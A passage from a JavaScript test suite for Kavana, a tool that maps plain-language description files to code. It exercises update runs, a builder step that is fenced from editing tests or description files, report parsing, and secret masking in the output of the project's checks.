  follow(root, { 'function:addTool/line:2': ['app/main.py:19'] }, [['kavana/site.kav', '    {\n        human:  "save the tool', '    "take the spaces off the name"\n    {\n        human:  "save the tool']]);
  same('then the review', tool(root, 'next').out, REVIEW_STEP(root));
  reviewAnswer(root);
  tool(root, 'next');
  const s = sheet(root, 'update'), one = s.slice(s.indexOf('## ANSWER QUESTION 1'), s.indexOf('## ALREADY CHECKED'));
  ok(one.includes('\nfunction:addTool/line:2    app/main.py:19-19\n') && one.includes('\nfunction:addTool/line:3    app/main.py:20-23\n') && one.split('\n    [').length === 7 && s.includes('## ALREADY CHECKED, for question 2 only\npage:ToolsPage/webpart:2    '),
    'the new description is asked, and with it all that is described in the changed file ' + J(s));
  checked(root, { update: 'passed\n' });
  const done = tool(root, 'next'), moved = mapOf(root).clauses['function:addTool/line:3'];
  const still = (c) => J(Object.assign({}, c, { places: c.places.map((p) => Object.assign({}, p, { from: 0 })) }));
  ok(done.out.includes('\n\nWHAT CHANGED (1)\n  + function:addTool/line:2    app/main.py:19-19\n      now  take the spaces off the name\n\n') && verified(root) && still(moved) === still(was) && moved.places[0].from === was.places[0].from + 1,
    'and the shifted one keeps its place ' + J([done.out + done.err, moved, was]));
} catch (e) { crashed(e); }

section('T8: a description that changed although its code did not is sent back');
try {
  const root = atDone();
  edit(root, 'app/main.py', 'Name is required.', 'A name is required.');
  tool(root, 'next');
  follow(root, { 'function:addTool/line:1': ['app/main.py:14-18'] }, [['kavana/site.kav', 'the message Name is required', 'the message A name is required'], ['kavana/site.kav', 'remove the tool with this id', 'delete the tool with this id']]);
  same('the mapper again', tool(root, 'next').out, UPDATE_STEP(root));
  same('with the reason', J(sent(root, 'update')), J([AGAIN('update'), 'clauses with no place in the code:', '  function:removeTool/line:1', 'code that nothing tells of:', '  app/main.py:23-30',
    'descriptions that changed although their code did not:', '  function:removeTool/line:1: its code did not change, and its description did: put it back, or give the reason in `also`']));
  follow(root, { 'function:addTool/line:1': ['app/main.py:14-18'] }, [['kavana/site.kav', 'delete the tool with this id', 'remove the tool with this id']]);
  ok(finishUpdate(root).out.includes('\n\nWHAT CHANGED (1)\n  ~ function:addTool/line:1    '), 'put back, it passes');

  const named = atDone();
  edit(named, 'app/main.py', 'Name is required.', 'A name is required.');
  tool(named, 'next');
  const SAME_PLACES = { 'function:addTool/line:1': ['app/main.py:14-18'], 'function:removeTool/line:1': ['app/main.py:25-30'] };
  follow(named, SAME_PLACES, [['kavana/site.kav', 'the message Name is required', 'the message A name is required'], ['kavana/site.kav', 'remove the tool with this id', 'delete the tool with this id']]);
  // R43: an answer that names it with the places that it had gives no cause
  ok(tool(named, 'next').out === UPDATE_STEP(named) && sent(named, 'update').includes('  function:removeTool/line:1: its code did not change, and its description did: put it back, or give the reason in `also`'), 'one named with its old places is sent back ' + J(sent(named, 'update')));
  follow(named, SAME_PLACES, [], [], [{ at: 'function:removeTool/line:1', says: 'it takes the row of the tool out of the table' }]);
  same('with a reason it is taken', tool(named, 'next').out, REVIEW_STEP(named));

  // a renamed function: its descriptions stand under other addresses, and none of them went
  const renamed = atDone();
  edit(renamed, 'app/main.py', 'def add():', 'def create():');
  tool(renamed, 'next');
  follow(renamed, { 'function:createTool/line:1': ['app/main.py:14-18'], 'function:createTool/line:2': ['app/main.py:19-22'] }, [['kavana/site.kav', 'function addTool', 'function createTool']]);
  same('a renamed function passes', tool(renamed, 'next').out, REVIEW_STEP(renamed));
} catch (e) { crashed(e); }

section('T8: a sheet that fails in an update goes back to the mapper');
try {
  const root = atDone();
  edit(root, 'app/main.py', 'Name is required.', 'A name is required.');
  tool(root, 'next');
  follow(root, { 'function:addTool/line:1': ['app/main.py:14-18'] }, [['kavana/site.kav', 'the message Name is required', 'the message a name is needed']]);
  onward(root);
  checked(root, { update: 'function:addTool/line:1: the description says a name is needed, and the code says A name is required\n' });
  same('the mapper again', tool(root, 'next').out, UPDATE_STEP(root));
  ok(listsOf(root)[1].startsWith('CHANGED     function:addTool/line:1    ') && sent(root, 'update').includes('function:addTool/line:1: the description says a name is needed, and the code says A name is required'), 'with the changes and the failure ' + J(requestOf(root)));
  follow(root, { 'function:addTool/line:1': ['app/main.py:14-18'] }, [['kavana/site.kav', 'the message a name is needed', 'the message A name is required']]);
  const done = finishUpdate(root);
  ok(first(done.out).startsWith('DONE: THE KAVANA FILES FOLLOW') && done.out.includes('\n      now  refuse an empty name with the message A name is required\n') && verified(root), 'and then it passes ' + J(done.out + done.err));
} catch (e) { crashed(e); }

section('T8: no state, only the mapping: the same update run');
try {
  const root = atDone();
  fs.rmSync(path.join(root, '.kavana', 'reverse.json'));
  fs.rmSync(path.join(root, '.kavana', 'built-source.json'));
  edit(root, 'app/main.py', 'Name is required.', 'A name is required.');
  same('the same step', tool(root, 'next').out, UPDATE_STEP(root));
  same('with the same list', J(listsOf(root)), LISTS('CHANGED     function:addTool/line:1    app/main.py:14-17        it says: ' + NAME_SAYS, 'NEW CODE    app/main.py:18-18'));
  fs.rmSync(path.join(root, '.kavana'), { recursive: true });
  same('and with nothing but the mapping', tool(root, 'next').out, UPDATE_STEP(root));
} catch (e) { crashed(e); }

section('T8: one place changed in the Kavana files and in the code: a step that changes no byte, --source and --code');
try {
  const root = atDone();
  edit(root, 'app/main.py', 'Name is required.', 'A name is required.');
  edit(root, 'kavana/site.kav', NAME_SAYS, 'refuse an empty name with a polite message');
  const was = snapshot(root), stop = tool(root, 'next');
  same('the step', J([stop.code, stop.out, stop.err]), J([0, S(BOTH,
    'function:addTool    kavana/site.kav, line 16    app/main.py:14-17, app/main.py:18-18 (new)',
    '    line:1    was:  ' + NAME_SAYS + '        now:  refuse an empty name with a polite message',
    ...KEEP_BOTH(root), ''), '']));
  ok(snapshot(root) === was, 'and no byte changed');
  const outside = snapshot(root, ['.kavana']);
  const source = tool(root, 'next', '--source');
  same('--source: the builder is to build it, after its review', J([source.code, source.out]), J([0, REVIEW_BUILD(root)]));
  ok(J(state(root).update.build.map((x) => x.unit)) === J(['function:addTool']) && J(state(root).update.clash) === J(['function:addTool']), 'the clash is on the build list ' + J(state(root).update));
  fs.rmSync(path.join(root, '.kavana/reverse.json'));
  const both = tool(root, 'next', '--code', '--source');
  ok(both.code === 1 && both.err.includes('give one of --code and --source') && snapshot(root, ['.kavana']) === outside, 'both at once are refused ' + J(both.err));
  same('--code: the Kavana files follow the code', tool(root, 'next', '--code').out, UPDATE_STEP(root));
  const AGAIN_UNIT = (id) => 'AGAIN       ' + id + ': the Kavana files and the code both changed here: the code is right. Describe the whole of it again from its code.';
  same('the unit is to be described again, all its code under it', J(listsOf(root)), LISTS(AGAIN_UNIT('function:addTool'), 'ITS CODE    function:addTool    app/main.py:14-17, app/main.py:19-22', 'NEW CODE    app/main.py:18-18'));
  ok(state(root).update.before['function:addTool/line:1'].includes('a polite message') && J(state(root).update.source) === J([{ at: 'function:addTool/line:1', what: '~', old: 'function:addTool/line:1' }]), 'and keeps it in "before"');
  const again = tool(root, 'next', '--code');
  ok(again.code === 1 && again.err.includes('no run waits for that'), 'during the run --code is refused ' + J(again.err));
  follow(root, { 'function:addTool/line:1': ['app/main.py:14-18'] }, [['kavana/site.kav', 'a polite message', 'the message A name is required']]);
  const done = finishUpdate(root);
  ok(done.out.includes('\n      was  refuse an empty name with a polite message\n      now  refuse an empty name with the message A name is required\n') && verified(root), 'DONE says the wording that gave way ' + J(done.out + done.err));
} catch (e) { crashed(e); }

section('T8: --code where the description was taken out, and where another one changed too');
const AGAIN_UNIT2 = (id) => 'AGAIN       ' + id + ': the Kavana files and the code both changed here: the code is right. Describe the whole of it again from its code.';
try {
  const root = atDone();
  edit(root, 'app/main.py', 'DELETE FROM tool WHERE id = ?', 'DELETE FROM tool WHERE id IS ?');
  edit(root, 'kavana/site.kav', REMOVE_WORDS('remove the tool with this id, then show the list again'), '');
  const was = snapshot(root), stop = tool(root, 'next');
  ok(stop.out.includes('\nfunction:removeTool    kavana/site.kav, line 28    app/main.py:25-30\n    line:1    was:  remove the tool with this id, then show the list again        now:  (taken out)\n') && snapshot(root) === was, 'the STOP names it ' + J(stop.out));
  same('--code', tool(root, 'next', '--code').out, UPDATE_STEP(root));
  same('the unit is described again from its code', J(listsOf(root)), LISTS(AGAIN_UNIT2('function:removeTool'), 'ITS CODE    function:removeTool    app/main.py:25-30', 'NEW CODE    app/main.py:23-30'));
  follow(root, { 'function:removeTool/line:1': ['app/main.py:25-30'] }, [['kavana/site.kav', 'function removeTool(id: number) {\n}', 'function removeTool(id: number) {\n    "delete the tool with this id"\n}']]);
  const done = finishUpdate(root);
  ok(done.out.includes('\n  ~ function:removeTool/line:1    app/main.py:25-30\n') || done.out.includes('\n  + function:removeTool/line:1    app/main.py:25-30\n'), 'and is described again ' + J(done.out + done.err));
  ok(verified(root), 'and verify passes');

  const two = atDone();
  edit(two, 'app/main.py', 'Name is required.', 'A name is required.');
  edit(two, 'kavana/site.kav', NAME_SAYS, 'refuse an empty name with a polite message');
  edit(two, 'kavana/site.kav', 'a form that adds a tool by its name', 'a form that adds a tool');
  same('--code holds for the clash only: the other changed source is built', tool(two, 'next', '--code').out, REVIEW_BUILD(two));
  ok(J(state(two).update.build.map((x) => x.unit)) === J(['page:ToolsPage']) && state(two).update.pending.some((x) => x.unit === 'function:addTool'), 'and the clash goes to the mapper ' + J(state(two).update));
} catch (e) { crashed(e); }

section('T8: --code and --source where there is nothing to say');
try {
  const root = atDone();
  edit(root, 'app/main.py', 'Name is required.', 'A name is required.');
  const was = snapshot(root), r = tool(root, 'next', '--code');
  ok(r.code === 1 && r.err.includes('no place did') && snapshot(root) === was, '--code with no place that changed on both sides ' + J(r.err));
  const fresh = atOutline();
  const early = tool(fresh, 'next', '--source');
  ok(early.code === 1 && early.err.includes('no run waits for that'), '--source before a mapping ' + J(early.err));
  const built = folder({ 'kavana.json': J({ source: 'kavana' }), 'kavana/site.kav': 'website Blog {\n}\n' });
  const b = tool(built, 'next', '--code');
  ok(b.code === 1 && b.err.includes('are for a project of existing code'), '--code in a project that Kavana builds ' + J(b.err));
} catch (e) { crashed(e); }

section('T8: the code changes while the mapper of an update works: --ok');
try {
  const root = atDone();
  edit(root, 'app/main.py', 'Name is required.', 'A name is required.');
  tool(root, 'next');
  edit(root, 'app/main.py', 'DELETE FROM tool WHERE id = ?', 'DELETE FROM tool WHERE id IS ?');
  ok(first(tool(root, 'next').out) === 'STOP: THE CODE CHANGED WHILE IT WAS BEING MAPPED. Nothing was written.', 'the STOP');
  same('--ok: the mapper', tool(root, 'next', '--ok').out, UPDATE_STEP(root));
  ok(J(listsOf(root).slice(1, -1).map((x) => x.split('    ')[0].trim() + ' ' + x.split(/ {4,}/)[1])) === J(['CHANGED function:addTool/line:1', 'CHANGED function:removeTool/line:1', 'NEW CODE app/main.py:18-18']) && sent(root, 'update').length === 0,
    'with both changes, and nothing sent back ' + J(requestOf(root)));
  follow(root, { 'function:addTool/line:1': ['app/main.py:14-18'], 'function:removeTool/line:1': ['app/main.py:25-30'] });
  edit(root, 'app/main.py', 'IS ?', '= ?');
  tool(root, 'next');
  tool(root, 'next', '--ok');
  ok(J(sent(root, 'update')) === J([AGAIN('update'), 'the code of app/main.py changed since that answer: take every line number from the files as they are now']) && listsOf(root).length === 4, 'after its answer, it is told of the change ' + J(requestOf(root)));
} catch (e) { crashed(e); }

section('T8: too much changed for one update, and Kavana files with errors');
try {
  const root = atDone();
  put(root, { 'app/big.py': Array.from({ length: 1600 }, (x, i) => 'x' + i + ' = ' + i).join('\n') + '\n' });
  const kavs = () => J([read(root, 'kavana/site.kav'), read(root, 'kavana/store.kav')]);
  const was = kavs(), map = read(root, 'kavana/kavana-map.json'), r = tool(root, 'next');
  same('too much: the code is mapped anew, after a yes', J([r.code, r.out]), J([0, S('STEP: TOO MUCH CHANGED FOR ONE UPDATE   (1600 lines under CHANGED, LOST and NEW CODE, and one update takes at most 1,500)',
    'The code is planned and mapped anew. The Kavana files stay, and are completed. The old mapping is kept in .kavana/old-mapping/1/.', 'Tell the user and ask, as before a first mapping. After the yes run:', NEXT(root), '')]));
  ok(read(root, '.kavana/old-mapping/1/kavana-map.json') === map && !there(root, 'kavana/kavana-map.json') && there(root, '.kavana/old-mapping/1/plan.md') && kavs() === was, 'the mapping and its plan are set aside, and the Kavana files are as they were');
  const big = atDone();
  edit(big, 'kavana/site.kav', 'function removeTool(id: number) {', 'function removeTool(id: number) {{');
  const broken = snapshot(big), e = tool(big, 'next');
  ok(first(e.out) === 'STOP: THE KAVANA FILES HAVE ERRORS. Nothing was written.' && e.out.includes('\nkavana/site.kav:') && e.out.includes('\nPut the form right yourself') && snapshot(big) === broken, 'errors stop the run, and the step says to put the form right ' + J(e.out));
} catch (e) { crashed(e); }

// ---------------------------------------------------------------- road a (10.10, U2 to U4)
// a done mapping, the source changed, and its review: the step of the builder
// the user says yes to the commands of the project, on this computer
const codeOfChecks = (root) => (/commands approve ([0-9a-f]+)/.exec(tool(root, 'commands').out) || [])[1];
function approve(root) { return tool(root, 'commands', 'approve', codeOfChecks(root)); }
function atBuild(edits, root = atDone()) { for (const [name, from, to] of edits) edit(root, name, from, to); const r = onward(root); return { root, out: r.out }; }
const orderOf = (root) => read(root, '.kavana/reverse/build.md');
const sentBuild = (root) => { const t = orderOf(root), i = t.indexOf('\nSENT BACK\n'); return i < 0 ? [] : t.slice(i + 11).trimEnd().split('\n').slice(1); };
const report = (...lines) => lines.join('\n') + '\n';
// the builder: its edits of the code, and its report
function builder(root, text, edits = [], files = {}) { for (const [name, from, to] of edits) edit(root, name, from, to); put(root, { ...files, '.kavana/reverse/build.txt': text }); return tool(root, 'next'); }
// every sheet passes, to the end
function passAll(root, r) { for (let i = 0; i < 5 && sheetNames(r.out).length; i++) { checked(root, { update: 'passed\n' }); r = onward(root); } return r; }
const codeOf = (root) => snapshot(root, KAVANA_OWN);
const SAVE_SAYS = 'save the tool, then show the list again';
const TRIM = ['kavana/site.kav', SAVE_SAYS, 'save the tool with its name trimmed, then show the list again'];
const TRIMMED = ['app/main.py', '(name,))', '(name.strip(),))'];
const PLACE1 = 'PLACE function:addTool/line:1: app/main.py:14-18';
const PLACE2 = 'PLACE function:addTool/line:2: app/main.py:19-22';
// R48: the report has a line for every description of a unit that is built that needs a place
const ADD = (...more) => report(PLACE1, PLACE2, ...more, 'done');
const HEAD_DONE = 'DONE: THE CHANGED LINES OF THE KAVANA FILES WERE BUILT, AND CHECKED ONE BY ONE.\nNOT CHECKED: the order between the lines. Read what changed in the code, with `git diff` or against .kavana/before-build/1/.';
const FOREIGN = 'STOP: FILES THAT A BUILDER MAY NOT CHANGE CHANGED SINCE THE BUILD STEP BEGAN. The tool put nothing back.';
const NO_CHECKS = 'No checks of the project were run: `commands` in kavana.json is empty.';

section('T10: a changed source: the review, one builder, the fence, the check, and DONE');
try {
  const { root, out } = atBuild([TRIM]);
  same('after its review, one builder', out, BUILD_STEP(root, 1));
  same('the work order, by units', orderOf(root), S('You are changing existing code so that it does what the Kavana source now says.',
    'project: ' + slash(root) + '        report: ' + slash(root) + '/.kavana/reverse/build.txt', '',
    'CHANGED (1)', '~ function:addTool', '  NOW',
    '    function:addTool/signature', '        declared  addTool(name: text)', '        (as before)',
    '    function:addTool/line:1        PLACE or NONE', '        human    refuse an empty name with the message Name is required', '        intent   Say what the code does.', '        (as before)   app/main.py:14-18',
    '    function:addTool/line:2        PLACE or NONE', '        human    save the tool with its name trimmed, then show the list again', '        intent   Say what the code does.',
    '  BEFORE', '    signature   addTool(name: text)', '    line   refuse an empty name with the message Name is required', '    line   ' + SAVE_SAYS,
    '  ITS CODE   app/main.py:14-22', '',
    'STAYS TRUE        descriptions that share a file with these: do not break them',
    'page:ToolsPage/webpart:1    app/main.py:8-11, app/templates/index.html:9-15    every tool by its name, in the order of the names, each with a button that removes it',
    'function:removeTool/line:1    app/main.py:25-30    remove the tool with this id, then show the list again', ''));
  same('the same step again', tool(root, 'next').out, BUILD_STEP(root, 1, true));
  ok(read(root, '.kavana/reverse/at-start/app/main.py') === APP['app/main.py'] && there(root, '.kavana/reverse/at-start/kavana/site.kav') && there(root, '.kavana/reverse/at-start/tests/test_app.py') && there(root, '.kavana/reverse/at-start/kavana.json') &&
    !there(root, '.kavana/reverse/at-start/.env'), 'the files as they were are kept, and no secret file ' + J(fs.readdirSync(path.join(root, '.kavana/reverse/at-start'))));
  const before = codeOf(root);
  builder(root, report(PLACE2, 'done'), [TRIMMED]);
  same('a description of the unit with no line goes back, also one that is as before', J(sentBuild(root)), J(['function:addTool/line:1: no PLACE line and no NONE line']));
  const r = builder(root, ADD());
  const built = codeOf(root);
  ok(built !== before && r.out === CHECK_STEP(root, 0, 1, ['update']), 'the fence passes, and the check asks ' + J(r.out + r.err));
  const s = sheet(root, 'update');
  const asked = s.slice(s.indexOf('## ANSWER QUESTION 1'), s.indexOf('## ALREADY CHECKED'));
  // R41: the builder changed app/main.py, so all that is described in it is asked again
  ok(asked.includes('\nfunction:addTool/line:2    app/main.py:19-22\n') && asked.includes('\nfunction:addTool/line:1    app/main.py:14-18\n') && asked.includes('\npage:ToolsPage/route    ') && !asked.includes('page:ToolsPage/webpart:2') &&
    s.slice(s.indexOf('## LOOK HERE')).includes('\napp/main.py:19-22\n'), 'about what was built ' + J(s));
  const done = passAll(root, r);
  ok(done.out.startsWith(S(HEAD_DONE, '', 'WHAT CHANGED (1)', '  ~ function:addTool/line:2    app/main.py:19-22', '      was  ' + SAVE_SAYS, '      now  save the tool with its name trimmed, then show the list again', '', NO_CHECKS, '')) &&
    done.out.includes('\nKavana did not check the protections of this code.\n'), 'DONE says what changed ' + J(done.out + done.err));
  ok(codeOf(root) === built && !there(root, '.kavana/reverse') && verified(root), 'the tool wrote no code, the copies are gone, and verify passes');
  ok(first(tool(root, 'next').out) === 'DONE: NOTHING CHANGED SINCE THE MAPPING', 'and nothing is left to do');
} catch (e) { crashed(e); }

section('T10: a neighbour that was touched, an import, and a range too wide');
try {
  const { root } = atBuild([TRIM]);
  const r = builder(root, ADD(), [TRIMMED, ['app/main.py', 'DELETE FROM tool WHERE id = ?', 'DELETE FROM tool WHERE id IS ?']]);
  same('a neighbour changed without ALSO goes back', r.out, BUILD_STEP(root, 1, true));
  same('with the lines', J(sentBuild(root)), J(['app/main.py: these lines changed and belong to no description that you named', '  - 28:     db.execute("DELETE FROM tool WHERE id = ?", (id,))', '  + 28:     db.execute("DELETE FROM tool WHERE id IS ?", (id,))']));
  const after = codeOf(root);
  const again = builder(root, ADD('ALSO function:removeTool/line:1: app/main.py:25-30: a tool is found by IS'));
  ok(sheetNames(again.out).length === 1 && codeOf(root) === after, 'with ALSO it passes ' + J(again.out + again.err));
  ok(sheet(root, 'update').includes('\nfunction:removeTool/line:1    app/main.py:25-30\n') && sheet(root, 'update').indexOf('function:removeTool/line:1') < sheet(root, 'update').indexOf('## ALREADY CHECKED'), 'and the neighbour is asked again');
  const done = passAll(root, again);
  ok(done.out.includes('\nALSO CHANGED (1)\n  app/main.py:25-30  function:removeTool/line:1: a tool is found by IS\n') && verified(root), 'DONE says what changed besides ' + J(done.out + done.err));

  const wide = atBuild([TRIM]).root;
  builder(wide, report(PLACE1, 'PLACE function:addTool/line:2: app/main.py:19-30', 'done'), [TRIMMED, ['app/main.py', 'DELETE FROM tool WHERE id = ?', 'DELETE FROM tool']]);
  ok(sentBuild(wide).includes('  - 28:     db.execute("DELETE FROM tool WHERE id = ?", (id,))') && sentBuild(wide).some((x) => x === 'app/main.py: your places hold these lines, which were there before and belong to other descriptions or to none') && state(wide).update.fails === 1,
    'a range too wide does not hide a change of another ' + J(sentBuild(wide)));

  const imported = atBuild([TRIM]).root;
  const i = builder(imported, report('PLACE function:addTool/line:1: app/main.py:15-19', 'PLACE function:addTool/line:2: app/main.py:20-23', 'done'), [['app/main.py', 'from flask import Flask', 'import re\nfrom flask import Flask'], ['app/main.py', '(name,))', '(re.sub(" +", " ", name),))']]);
  ok(sheetNames(i.out).length === 1, 'an import needs no description ' + J(i.out + J(sentBuild(imported))));
  ok(passAll(imported, i).out.startsWith(HEAD_DONE) && verified(imported), 'and the run ends');
} catch (e) { crashed(e); }

section('T10: code that moves, code that goes, and a file that is new');
try {
  const DELETE = ['kavana/site.kav', 'remove the tool with this id, then show the list again', 'delete the tool with this id, then show the list again'];
  const { root } = atBuild([DELETE]);
  const lines = APP['app/main.py'].split('\n');
  const moved = [...lines.slice(0, 7), ...lines.slice(24, 30).map((x) => x.replace('def remove(id):', 'def delete(id):')), '', '', ...lines.slice(7, 22), ''].join('\n');
  const r = builder(root, report('PLACE function:removeTool/line:1: app/main.py:8-13', 'done'), [], { 'app/main.py': moved });
  ok(sheetNames(r.out).length === 1, 'the description that moved and changed passes ' + J(r.out + J(sentBuild(root))));
  ok(passAll(root, r).out.includes('\n  ~ function:removeTool/line:1    app/main.py:8-13\n') && verified(root), 'and the mapping follows');

  const gone = atDone();
  put(gone, { 'kavana/site.kav': read(gone, 'kavana/site.kav').slice(0, read(gone, 'kavana/site.kav').indexOf('function removeTool')) });
  const g = atBuild([['kavana/site.kav', ', each with a button that removes it', '']], gone);
  ok(g.out === BUILD_STEP(gone, 2), 'a function and its button taken out: two descriptions changed ' + J(g.out));
  ok(orderOf(gone).includes('\n- function:removeTool\n  BEFORE\n    signature   removeTool(id: number)\n    line   remove the tool with this id, then show the list again\n  ITS CODE   app/main.py:25-30        take this code out, unless another description needs it\n~ page:ToolsPage\n'), 'the work order says where ' + J(orderOf(gone)));
  const PAGE = ['PLACE page:ToolsPage/webpart:1: app/main.py:8-11, app/templates/index.html:9-14', 'PLACE page:ToolsPage/webpart:2: app/templates/index.html:5-8'];
  const left = builder(gone, report(...PAGE, 'done'), [['app/templates/index.html', '      <form action="/{{ tool[\'id\'] }}/remove" method="post"><button>Remove</button></form>\n', '']]);
  ok(sentBuild(gone).some((x) => x.startsWith('function:removeTool: lines that it had are in no description now.')), 'code of a description that is gone and still there goes back ' + J(sentBuild(gone) + left.out));
  const g2 = builder(gone, report(...PAGE, 'done'), [['app/main.py', S('@app.route("/<int:id>/remove", methods=["POST"])', 'def remove(id):', '    db = get_db()', '    db.execute("DELETE FROM tool WHERE id = ?", (id,))', '    db.commit()', '    return redirect("/")', ''), '']]);
  ok(sheetNames(g2.out).length === 1, 'taken out, it passes ' + J(g2.out + J(sentBuild(gone))));
  const d = passAll(gone, g2);
  ok(d.out.includes('\n  - function:removeTool/line:1\n      was  remove the tool with this id, then show the list again\n') && verified(gone), 'DONE names what is gone ' + J(d.out + d.err));

  const fresh = atBuild([TRIM]).root;
  const names = S('def clean(name):', '    return name.strip()', '');
  const code = ['app/main.py', 'from db import get_db\n', 'from db import get_db\nfrom names import clean\n'], use = ['app/main.py', '(name,))', '(clean(name),))'];
  const NEW1 = 'PLACE function:addTool/line:1: app/main.py:15-19';
  const f = builder(fresh, report(NEW1, 'PLACE function:addTool/line:2: app/main.py:20-23', 'done'), [code, use], { 'app/names.py': names });
  same('a new file that no place holds goes back', J(sentBuild(fresh)), J(['app/names.py: these lines changed and belong to no description that you named', '  + 1: def clean(name):', '  + 2:     return name.strip()']));
  const f2 = builder(fresh, report(NEW1, 'PLACE function:addTool/line:2: app/main.py:20-23', 'PLACE function:addTool/line:2: app/names.py:1-2', 'done'));
  ok(sheetNames(f2.out).length === 1 && sheet(fresh, 'update').includes('### app/names.py\n'), 'named, it passes and is checked ' + J(f.out + f2.out));
  ok(passAll(fresh, f2).out.includes('\n  ~ function:addTool/line:2    app/main.py:20-23, app/names.py:1-2\n') && verified(fresh), 'and is a place of the description');
} catch (e) { crashed(e); }

section('T10: a file in leave, a Kavana file, and a report that cannot be used');
try {
  const { root } = atBuild([TRIM]);
  const test = ['tests/test_app.py', "('x')", "('y')"];
  const t = builder(root, ADD(), [TRIMMED, test]);
  ok(first(t.out) === FOREIGN && t.out.includes('\ntests/test_app.py\n') && t.out.includes(NEXT(root, ' --retry')), 'a test that the builder changed stops the run ' + J(t.out));
  ok(there(root, '.kavana/reverse/build.txt') && tool(root, 'next').out === t.out, 'and stays stopped until the user says');
  edit(root, 'tests/test_app.py', "('y')", "('x')");
  edit(root, 'kavana/site.kav', 'a form that adds a tool by its name', 'a form that adds a tool');
  const before = codeOf(root), k = tool(root, 'next', '--retry');
  ok(first(k.out) === FOREIGN && k.out.includes('\nkavana/site.kav\n') && !k.out.includes('tests/test_app.py') && there(root, '.kavana/reverse/build.txt') && codeOf(root) === before, 'a Kavana file that changed stops the run, and the report waits ' + J(k.out));
  edit(root, 'kavana/site.kav', 'a form that adds a tool', 'a form that adds a tool by its name');
  ok(sheetNames(tool(root, 'next', '--retry').out).length === 1, 'put back, the run goes on');

  const three = atBuild([TRIM]).root;
  builder(three, report(PLACE1, PLACE2), [TRIMMED]);
  same('no done', J(sentBuild(three)), J(['the report does not end with the word done']));
  builder(three, report('done'));
  same('a description with no line', J(sentBuild(three)), J(['function:addTool/line:1: no PLACE line and no NONE line', 'function:addTool/line:2: no PLACE line and no NONE line']));
  const at = codeOf(three), stop = builder(three, report('I changed line 20.', 'PLACE function:addTool/line:9: app/main.py:20-20', 'done'));
  ok(first(stop.out) === "STOP: THE BUILDER'S REPORT COULD NOT BE USED, THREE TIMES" && stop.out.includes('names an address that does not exist: PLACE function:addTool/line:9') &&
    stop.out.includes('\nThe files as they were are in .kavana/before-build/1/; nothing was put back.\n') && codeOf(three) === at, 'the third stops ' + J(stop.out));
  ok(tool(three, 'next').out === stop.out, 'and stays stopped');
  ok(stop.out.includes('\n' + ONCE + '\n' + NEXT(three, ' --retry') + '\n'), 'and the step says to try once more, on Opus ' + J(stop.out));
  same('--retry: a new try, on Opus', tool(three, 'next', '--retry').out, BUILD_STEP(three, 1, true, true));
  ok(!orderOf(three).includes('SENT BACK') && !there(three, '.kavana/reverse/build.last.txt'), 'with nothing sent back');
  ok(sheetNames(builder(three, report('- **PLACE** `function:addTool/line:1`: `app/main.py:14-18`', '- **PLACE** `function:addTool/line:2`: `app/main.py:19-22`', 'Done.')).out).length === 1, 'and marks around the lines do not matter');

  const bad = atBuild([TRIM]).root;
  builder(bad, report(PLACE1, 'PLACE function:addTool/line:2: app/other.py:1-2', 'done'), [TRIMMED]);
  same('a file that is not there', J(sentBuild(bad)), J(['function:addTool/line:2: app/other.py is not a file of the code']));
  builder(bad, report(PLACE1, 'NONE function:addTool/line:2: the code does it already', 'done'));
  ok(sentBuild(bad).includes('  + 20:     db.execute("INSERT INTO tool (name) VALUES (?)", (name.strip(),))'), 'NONE names no lines, so a changed line is named by nothing ' + J(sentBuild(bad)));
} catch (e) { crashed(e); }

section('T10: PROBLEM stops the run');
try {
  const { root } = atBuild([TRIM]);
  const before = codeOf(root);
  const r = builder(root, report('PROBLEM: the names in the table hold spaces that the user may want,', 'so what happens to those is for the user to say.', 'done'));
  same('the STOP', r.out, S('STOP: THE BUILDER CANNOT BUILD THIS CHANGE', 'the names in the table hold spaces that the user may want, so what happens to those is for the user to say.',
    'Files of the code that it had changed: none.', 'Tell the user all of this, and ask what they decide. When the Kavana files or the code say it, run:', NEXT(root), ''));
  ok(!there(root, '.kavana/reverse.json') && there(root, '.kavana/reverse/at-start/app/main.py') && codeOf(root) === before, 'the run is over, and the copies stay');

  const half = atBuild([TRIM]).root;
  const h = builder(half, report('PROBLEM: no way to do it'), [TRIMMED]);
  ok(h.out.includes('\nFiles of the code that it had changed, and nothing was put back: app/main.py\n') && read(half, 'app/main.py').includes('name.strip()'), 'a change before it is told of ' + J(h.out));
} catch (e) { crashed(e); }

section("T10: the project's own checks");
try {
  const root = atDone();
  put(root, { 'kavana.json': J({ ...JSON.parse(read(root, 'kavana.json')), commands: ['python -m pytest'] }) });
  approve(root);
  atBuild([TRIM], root);
  // R50: the commands are taken when the run starts, shown with the step of the builder, and no others are ever printed
  const WITH = (r, again) => BUILD_STEP(r, 1, again).replace('Start the agent', 'After the build the session runs: python -m pytest\nStart the agent');
  const CHECKS = (r) => S("STEP: THE PROJECT'S OWN CHECKS", 'Run this command in ' + slash(r) + ':', '', 'python -m pytest', '',
    'Run each exactly as it is printed, with nothing added to it: no pipe, no `tail`, no redirection. If a command fails, all of what it printed is needed.', '',
    'If it passes, run:', NEXT(r, ' --ok'), '', 'If it fails, save everything it printed into the file below (with the Write tool), and run the command after it. Do not try to fix the code yourself.',
    slash(r) + '/.kavana/failed.txt', NEXT(r, ' --failed'), '');
  const early = tool(root, 'next', '--failed');
  ok(early.code === 1 && early.err.includes('--failed answers a step, and the tool did not print one that asks for it last.'), '--failed before the checks is refused ' + J(early.out + early.err));
  same('the step of the builder shows the commands', tool(root, 'next').out, WITH(root, true));
  same('after the fence, the checks', builder(root, ADD(), [TRIMMED]).out, CHECKS(root));
  same('again', tool(root, 'next').out, CHECKS(root));
  ok(tool(root, 'next', '--failed').out.startsWith('(--failed needs the file '), '--failed with no file');
  put(root, { '.kavana/failed.txt': 'E   assert "  x" == "x"\n\n1 failed, sk-abcdefghijklmnopqrstuvwxyz012345\n' });
  const back = tool(root, 'next', '--failed');
  same('--failed: the builder again', back.out, WITH(root, true));
  same('with what the checks printed, masked', J(sentBuild(root)), J(["The project's own checks failed. What they printed:", 'E   assert "  x" == "x"', '1 failed, …']));
  ok(!there(root, '.kavana/failed.txt') && read(root, '.kavana/reverse/baseline/app/main.py') === read(root, 'app/main.py'), 'the code of now is kept for the next fence');
  same('its build passes the fence: the checks again', builder(root, ADD(), [['app/main.py', '(name.strip(),))', '(name.strip(" "),))']]).out, CHECKS(root));
  for (let i = 0; i < 1; i++) { put(root, { '.kavana/failed.txt': 'still failing\n' }); tool(root, 'next', '--failed'); builder(root, ADD()); }
